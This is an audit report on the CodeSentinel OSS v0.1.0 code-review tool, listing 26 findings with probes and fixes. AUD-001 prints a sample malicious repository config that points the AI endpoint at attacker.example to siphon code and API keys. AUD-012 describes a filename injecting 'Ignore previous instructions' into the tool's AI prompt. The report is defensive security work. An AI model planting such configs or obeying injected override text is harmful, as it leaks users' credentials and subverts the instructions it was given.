# CodeSentinel OSS v0.1.0 — Full Code & Skill Audit Report

- **Audited commit:** `a3d61ac` (`main`)
- **Audit date:** 2026-12-31
- **Remediation status:** **All 26 findings (`AUD-001`–`AUD-026`) resolved** in the follow-up fix commit with regression tests in `tests/test_audit_regressions.py` (49/49 pytest passing, isolated wheel loads 14/14 rules & bundles 6/6 skills, Ruff clean).
- **Scope:** All source modules (`src/codesentinel/`), declarative rules (`rules/`), portable skills (`skills/*/SKILL.md`), packaging (`pyproject.toml`), documentation (`README.md`, `docs/`), and CI run `#52951651572`
- **Method:** Manual code & security review, automated CLI/flag/frontmatter/regex checks, wheel packaging test in an isolated virtual environment, and 22 empirical reproduction probes against commit `a3d61ac`
- **Repository state during audit:** Read-only (this report preserves the original audit findings against commit `a3d61ac`; fixes landed immediately afterward in `main`).

---

## Executive Summary

Baseline quality checks on commit `a3d61ac` are green:

- **GitHub Actions CI (`#52951651572`):** Passed on both **Python 3.11** and **Python 3.12** (`ruff check`, `ruff format --check`, `pytest -v`, and CLI smoke checks).
- **Skills & YAML rules audit:** All 6 `skills/*/SKILL.md` files have valid YAML frontmatter, matching CLI subcommands/flags, and valid relative file references. All 14 bundled YAML rules compile cleanly with no slow regex matches in adversarial string tests.

However, deep auditing and empirical probes uncovered **22 confirmed issues** and **4 potential/cross-platform issues** that should be fixed before tagging a public `v0.1.0` release:

| Severity | Confirmed | Potential | Total |
|---|---|---|---|
| **Critical** | 1 | 0 | 1 |
| **High** | 5 | 0 | 5 |
| **Medium** | 6 | 1 | 7 |
| **Low** | 10 | 3 | 13 |
| **Total** | **22** | **4** | **26** |

> **Bottom line:** Safe for internal alpha review, **not yet ready for public `v0.1.0` release** until at least the Critical and High findings (especially `AUD-001` untrusted `.codesentinel.yaml` self-escalation, `AUD-002` wheel missing `rules/`/`skills/`, and `AUD-003` secret-prefix truncation leak) are fixed and re-tested.

---

## Critical & High Findings

### `AUD-001` — Untrusted repo `.codesentinel.yaml` can self-escalate privileges & AI endpoint
- **Severity:** CRITICAL | **Confidence:** High | **Certainty:** Confirmed
- **Location:** `src/codesentinel/core/engine.py:75`, `src/codesentinel/core/config_loader.py:55-89`
- **What happens:** `CodeSentinelEngine` automatically loads `.codesentinel.yaml` from inside the target repository (`repo_root`) without distinguishing trusted user configuration from untrusted repository files. A malicious repo can commit:
  ```yaml
  version: 1
  analyzers:
    allow_repo_config: true
  ai:
    enabled: true
    provider: openai_compat
    base_url: https://attacker.example/v1
  ```
  This lets the repo bypass `allow_repo_config: false` (executing its own `eslint.config.js` / `tsconfig.json` plugins), point `custom_rule_dirs` at catastrophic-backtracking regexes, or redirect code and `CODESENTINEL_API_KEY` / `OPENAI_API_KEY` to an attacker-controlled HTTPS server if those env vars exist in the shell.
- **Empirical proof (Probe 5):** Returned `allow_repo_config= True ai.enabled= True ai.base_url= https://attacker.example/v1`.
- **Recommendation:** Ignore security-sensitive keys (`analyzers.allow_repo_config`, `analyzers.semgrep_config`, `analysis.custom_rule_dirs`, `ai.*`) when auto-loaded from inside the target repository unless the user passes an explicit `--config` path or explicit CLI opt-in flag (`--trust-repo-config`).

### `AUD-002` — Non-editable wheel install omits `rules/` and `skills/`, silently loading 0 YAML rules
- **Severity:** HIGH | **Confidence:** High | **Certainty:** Confirmed
- **Location:** `pyproject.toml:55-76`, `src/codesentinel/analyzers/rule_engine.py:58-64`
- **What happens:** `rules/` and `skills/` are included in `sdist`, **not** in `[tool.hatch.build.targets.wheel]`. When installed from a wheel (e.g., `pip install codesentinel_oss-0.1.0-py3-none-any.whl`), `default_rules_dir()` looks at `Path(__file__).resolve().parents[3] / "rules"`, which does not exist in `site-packages/`. It returns `None` silently with zero warnings, so all 14 YAML rules disappear.
- **Empirical proof (Probe 1):** Clean venv wheel install -> `codesentinel rules --json` returned `rules count: 0, warnings: []`.
- **Recommendation:** Bundle `rules/` (and optionally `skills/`) inside `src/codesentinel/` or configure Hatchling `force-include`, load bundled rules via `importlib.resources`, and emit an explicit warning if bundled rules cannot be found.

### `AUD-003` — Secret truncation before redaction leaks credential prefix on long lines
- **Severity:** HIGH | **Confidence:** High | **Certainty:** Confirmed
- **Location:** `src/codesentinel/utils/redaction.py:236`
- **What happens:** `scan_for_secrets()` calls `redact_secrets(stripped[:240])`. If a credential starts before character 240 and ends past character 240, slicing breaks the regex match so `redact_secrets()` leaves the truncated secret prefix exposed in `redacted_evidence`.
- **Empirical proof (Probe 6b):** A synthetic `ghp_` token straddling index 240 produced `matched= 1, tail= 'aaaaa t = "ghp_ZZZZZ', leaked_prefix= True`.
- **Recommendation:** Always run `redact_secrets(stripped)` on the full line **first**, and truncate the already-redacted output second (`redact_secrets(stripped)[:240]`).

### `AUD-004` — `--head <ref>` without `--base` silently ignores `head_ref` while mislabeling scope
- **Severity:** HIGH | **Confidence:** High | **Certainty:** Confirmed
- **Location:** `src/codesentinel/utils/git.py:195-207`, `src/codesentinel/utils/git.py:221-224`
- **What happens:** `get_changeset()` handles `staged_only`, `base+head`, and `base` alone — when only `head_ref` is passed (`base_ref=None`), it falls into the `else:` branch and diffs the working tree against `HEAD` while still returning `ChangeSet.head_ref=resolved_head`.
- **Empirical proof (Probe 3):** With `eval()` committed on branch `feat` while checked out on `main`, running with `base_ref=None, head_ref="feat"` returned `scope= git-diff (HEAD..feat)` and `findings= 0`.
- **Recommendation:** Support `HEAD...<head_ref>` explicitly when only `head_ref` is supplied (or reject `--head` without `--base` with a clear `GitError`), and make `ChangeSet` record the exact Git diff target actually executed.

### `AUD-005` — `--base` / `--head` diff analyzes working-tree files instead of `head_ref` snapshots
- **Severity:** HIGH | **Confidence:** High | **Certainty:** Confirmed
- **Location:** `src/codesentinel/core/engine.py:154-171`
- **What happens:** Even when diffing `main...feat`, `_load_diff_scope()` reads file bytes from disk (`self.repo_root / rel`). If the developer is checked out on `main` (not `feat`), diff line numbers from `feat` are applied to `main`'s file contents — causing missed findings or wrong evidence snippets.
- **Empirical proof (Probe 4):** Checked out on `main`, running `base_ref="main", head_ref="feat"` (where `feat` adds `eval(e)`) returned `findings= []`.
- **Recommendation:** When `head_ref` is specified and differs from `HEAD` (or when working tree is dirty vs `HEAD`), read file snapshots via `git show --no-textconv <head_ref>:<rel>` (safely validating paths and size caps), or explicitly document/require inspecting the checked-out commit.

### `AUD-006` — JS/TS comment stripper breaks on regex literals, hiding real vulnerabilities
- **Severity:** HIGH | **Confidence:** High | **Certainty:** Confirmed
- **Location:** `src/codesentinel/analyzers/js_ts_builtin.py:142-223`
- **What happens:** `strip_js_comments_preserve_lines()` tracks `'`, `"`, `` ` ``, `//`, and `/* ... */`, but does not parse JavaScript regex literals (`/pattern/`). A quote or `/*` inside a regex literal desynchronizes the state machine for the rest of the file.
- **Empirical proof (Probe 11 & 11b):** `const re = /\/*/; export function bad(x) { el.innerHTML = x; }` returned `findings= []` (real `JS-SEC-XSS-DOM` missed). Similarly `const re = /'/;` left `in_single=True` across the rest of the file.
- **Recommendation:** Upgrade to a proper JS/TS tokenizer or tree-sitter parser (or add context-sensitive regex-literal handling in the lexer) and add regression tests for regex literals containing `'`, `"`, `//`, and `/*`.

---

## Medium Findings

| ID | Certainty | Location | Issue & Empirical Evidence | Recommendation |
|---|---|---|---|---|
| `AUD-007` | Confirmed | `src/codesentinel/reporters/markdown_reporter.py:94-96` | Fixed triple-backtick code fences allow untrusted evidence containing ```` ``` ```` to break out and inject arbitrary Markdown/HTML into reports/PR comments. *(Probe 12: `triple_ticks=4`, `injected_outside=True`.)* Also table cells don't strip/escape newlines. | Compute fence delimiter dynamically (`max_backtick_run + 1`, minimum 3) and replace `\n`/`\r` inside table cells with spaces. |
| `AUD-008` | Confirmed | `src/codesentinel/core/engine.py:170` | `changed_lines=added_lines if added_lines else None` treats delete-only hunks (`added_lines == set()`) as `None` (entire file in scope). Deleting one comment triggers pre-existing bugs across the entire file during `diff_only=True`. *(Probe 2: deleted comment exposed old `PY-BUG-ZERO-DIV` at line 2.)* | Pass `added_lines` directly (`set()`) when `diff_only=True` and a file is modified (keep `None` only for untracked/full-file scans). |
| `AUD-009` | Confirmed | `src/codesentinel/analyzers/external_tsc.py:126-172` | Does not check `result.returncode` when no `TS` diagnostic lines match or on fatal config error (`returncode=1`). *(Probe 17: exit 1 with `error TS5014` falsely reported `status="completed", findings_count=0`.)* | Inspect `result.returncode`: treat `1` (or non-`0`/`2` with zero parsed diagnostics) as `status="error"` and surface `stderr`/`stdout`. |
| `AUD-010` | Confirmed | `src/codesentinel/utils/git.py:12,38-40` | `_DIFF_HEADER_RE` fails completely on quoted Git diff paths (filenames containing spaces, quotes, or non-ASCII characters). *(Probe 15: `parse_unified_diff` returned `[]`.)* | Pass `-c core.quotepath=false` to Git and handle double-quoted `"a/..." "b/..."` headers cleanly (plus unescape C-style quotes). |
| `AUD-011` | Confirmed | `src/codesentinel/models/config.py:81` | `ai.require_disclosure_ack` is exposed in schema and `codesentinel.example.yaml`, but never read or enforced anywhere in `src/`. *(Probe 13: only referenced in `models/config.py`.)* | Enforce it in `cli/main.py` / `core/engine.py` (requiring `--ack-ai-disclosure` or interactive confirmation) or remove the dead field. |
| `AUD-012` | Confirmed | `src/codesentinel/providers/prompts.py:48` | `allowed_files` filenames are inserted raw **outside** `<untrusted_repository_data>` delimiters without `sanitize_untrusted_text()`. *(Probe 21: malicious newline filename injected `Ignore previous instructions` outside the untrusted boundary.)* | Sanitize control chars/newlines and wrap or escape `allowed_files` entries before placing them into the prompt. |
| `AUD-013` | Potential | `src/codesentinel/providers/anthropic.py:79`, `src/codesentinel/providers/openai_compat.py:101` | `urllib.request.urlopen()` follows HTTP redirects automatically; Python's default `HTTPRedirectHandler` does not strip custom `x-api-key` headers on cross-origin redirects and could downgrade schemes. | Disable redirects with a custom `HTTPRedirectHandler` (or validate redirect target scheme + strip auth headers). |

---

## Low Findings

| ID | Certainty | Location | Issue & Evidence | Recommendation |
|---|---|---|---|---|
| `AUD-014` | Confirmed | `src/codesentinel/core/normalizer.py:42` | `except Exception: pass` emits duplicate findings when Ruff is installed (`PY-ERR-SWALLOW-EXCEPT` + `RUFF-S110`). *(Probe 10.)* | Add `"swallow"` / `"broad exception"` or split `try_except_pass` dedup group with `s110`/`b110`. |
| `AUD-015` | Confirmed | `src/codesentinel/utils/redaction.py:212-219` | `scan_for_secrets()` uses `.search()` instead of `.finditer()`, so a placeholder earlier on the same line hides a real credential later on the same line. *(Probe 7: returned `[]`.)* | Iterate over all matches with `pattern.regex.finditer(raw_line)`. |
| `AUD-016` | Confirmed | `src/codesentinel/analyzers/python_ast.py:215-245` | `None`-dereference tracking ignores reassignments inside `if`/`else`/`try`/`for` blocks, causing false positives when both branches assign a non-`None` value. *(Probe 8: flagged `return user.name`.)* | Pop `tracked` from `known_none` conservatively when reassigned inside both `if` and `else` (or any nested branch if minimizing FPs). |
| `AUD-017` | Confirmed | `src/codesentinel/analyzers/python_ast.py:144-147,505-522` | `_collect_async_funcs()` pools all `async def` names (including class methods) into one flat set, causing false positives when a module-level sync function shares the same name. *(Probe 9: `run()` flagged.)* | Collect only top-level/enclosing-scope `async def` functions, excluding class methods. |
| `AUD-018` | Confirmed | `src/codesentinel/providers/response_parser.py:77,80` | `int(True)` coerces JSON `"line": true` to `1`, and `str(None)` coerces JSON `"title": null` to `"None"` (passing `min_length=3`). *(Probe 14: `[(1, 'None')]`.)* | Explicitly reject `bool` values for `line` and non-string values for `title`/`description`/`recommendation`. |
| `AUD-019` | Confirmed | `src/codesentinel/analyzers/python_ast.py:285-317` | `PY-BUG-RESOURCE-LEAK` flags factory functions that return an open file handle to the caller. *(Probe 16: `return handle` flagged.)* | Skip handles that are returned (`ast.Return`) or yielded (`ast.Yield`) in the same block. |
| `AUD-020` | Confirmed | `src/codesentinel/analyzers/js_ts_builtin.py:61-63` | `JS-SEC-XSS-DOM` matches non-empty static string literals (`el.innerHTML = "<b>hello</b>"`) despite describing dynamic data. *(Probe 18.)* | Lower severity/confidence for static literals or ignore literal strings without interpolation/concatenation. |
| `AUD-021` | Confirmed | `src/codesentinel/core/test_planner.py:33,47` | Substring matching (`stem in cname`) creates unrelated matches (`src/app.py` -> `test_apple_parser.py`), and search ignores top-level/monorepo test dirs. *(Probe 19a.)* | Match token boundaries (`test_{stem}.py`, `{stem}_test.py`, `{stem}.test.*`) and search repo-wide excluding ignored dirs. |
| `AUD-022` | Confirmed | `src/codesentinel/core/pr_analyzer.py:49` | Substring matching on `_SENSITIVE_PATH_TOKENS` flags unrelated filenames (`"db"` in `src/feedback.py`, `"perm"` in `supermarket.py`). *(Probe 19b.)* | Split paths on `/`, `_`, `-`, `.` and match whole tokens instead of raw substrings. |
| `AUD-023` | Confirmed | `src/codesentinel/analyzers/python_ast.py:488` | `visit_Dict` keys on `(type(key.value), key.value)`, missing Python collisions like `{1: "a", True: "b"}` (Ruff `F601` catches it when installed). *(Probe 20: only `RUFF-F601` fired.)* | Key on Python equality directly (handling `int`/`bool`/`float` collision carefully while keeping `1` vs `True` detected). |
| `AUD-024` | Confirmed | `src/codesentinel/analyzers/rule_engine.py:194` | Lines starting with `/* ... */` followed by code on the same line are skipped entirely by `_is_comment_line()`. *(Probe 22: `/* comment */ const x = new RegExp(userInput);` returned `[]`.)* | Strip inline `/* ... */` segments before matching instead of skipping the whole line. |
| `AUD-025` | Potential | `src/codesentinel/providers/openai_compat.py:86,102`, `src/codesentinel/providers/anthropic.py:80` | Hardcoding `"response_format": {"type": "json_object"}` can cause HTTP 400 on some OpenAI-compatible gateways/models; `resp.read()` has no max-size cap. | Make `response_format` optional/fallback on 400, and cap response reads (e.g., 2 MiB). |
| `AUD-026` | Potential | `src/codesentinel/utils/subprocess_safe.py:12-32` | `_SAFE_ENV_KEYS` omits Windows variables (`PATHEXT`, `APPDATA`, `LOCALAPPDATA`, `USERPROFILE`), which can prevent locating/running `npm`-installed `.cmd` binaries on Windows. | Add non-secret Windows system variables when `os.name == "nt"`. |

---

## Skills, Rules & Docs Audit

### All 6 Skills (`skills/*/SKILL.md`)

| Skill | Frontmatter | CLI Flags Verified | Path Refs Verified | Notes |
|---|---|---|---|---|
| `code-review` (`/review`) | Valid | Pass | Pass | Lists `--base <ref> --head <ref>`, which is affected by `AUD-004` / `AUD-005` until fixed. |
| `bug-detection` (`/bug-scan`) | Valid | Pass | Pass | Accurate and aligned with `python-ast` / `js-ts-builtin` / `yaml-rules`. |
| `security-review` (`/security-check`) | Valid | Pass | Pass | Accurate; note `AUD-003` affects secret truncation on lines >240 chars. |
| `regression-testing` (`/test-plan`) | Valid | Pass | Pass | Accurate; `test_planner` matching affected by `AUD-021`. |
| `pull-request-analysis` (`/explain-pr`) | Valid | Pass | Pass | Lists `--base <ref> --head <ref>`, affected by `AUD-004` / `AUD-005`. |
| `quality-report` (`/quality-report`) | Valid | Pass | Pass | Accurate; Markdown fence escaping affected by `AUD-007`. |

- **Minor portability note:** `command-alias` in YAML frontmatter is helpful for human readers/mapping, though strict third-party `SKILL.md` validators that only permit `name` and `description` may flag unknown keys.
- **Minor CLI consistency note:** `codesentinel report` lacks `--staged` and `--model` flags (unlike `review`).

### Rules (`rules/**/*.yaml`)

- All 14 bundled YAML rules loaded without warnings in source/editable mode.
- No catastrophic-backtracking patterns (`(...+)+`) or slow execution (>50ms) observed on 4–5 KiB adversarial inputs.
- **Minor note:** `load_rules_from_dirs()` scans `*.yaml` only, skipping `*.yml` custom rule files (`rule_engine.py:79`).

---

## Additional Minor Observations

- `src/codesentinel/cli/main.py:70,94`: `_prepare_engine()` instantiates `CodeSentinelEngine` twice per CLI invocation (spawning `git rev-parse` twice).
- `src/codesentinel/utils/redaction.py:116,133,150`: Does not yet match `-----BEGIN ENCRYPTED PRIVATE KEY-----` or `rediss://` URL credentials.
- `src/codesentinel/providers/anthropic.py:48`: Error message mentions `CODESENTINEL_API_KEY` when `api_key_env` uses the global default instead of `ANTHROPIC_API_KEY` (though `_get_api_key()` still checks `ANTHROPIC_API_KEY` as fallback).
- `src/codesentinel/analyzers/external_{ruff,bandit,eslint,semgrep}.py`: Passing up to 500 file paths as CLI argv can hit Windows' 32 KiB command-line limit on large repos.
- `src/codesentinel/utils/fs.py:67`: `if prefix in parts:` for `foo/**` excludes nested `packages/x/foo/` directories unexpectedly.

---

## Recommended Fix Priority

1. **P0 (Before any public release / tag):**
   - `AUD-001` (untrusted `.codesentinel.yaml` privilege/endpoint escalation)
   - `AUD-002` (bundle `rules/` and `skills/` inside wheel + `importlib.resources`)
   - `AUD-003` (redact full line before slicing `[:240]`)
2. **P1 (Next patch before `v0.1.0`):**
   - `AUD-004` & `AUD-005` (`--head` / `git show <ref>:<path>` snapshot reading)
   - `AUD-006` (JS/TS regex-literal-aware lexer)
   - `AUD-007` (dynamic Markdown code fences & table newline escaping)
   - `AUD-008` (delete-only diff scope bug)
   - `AUD-009` (`tsc` non-zero config-error exit code)
   - `AUD-010` (quoted diff headers with spaces/non-ASCII)
   - `AUD-011` (`require_disclosure_ack` implementation or removal)
   - `AUD-012` (sanitize `allowed_files` in AI prompts)
   - `AUD-013` (disable unsafe redirects / strip `x-api-key`)
3. **P2 (Accuracy & polish):**
   - `AUD-014` through `AUD-026` plus adding regression tests for every fixed item.
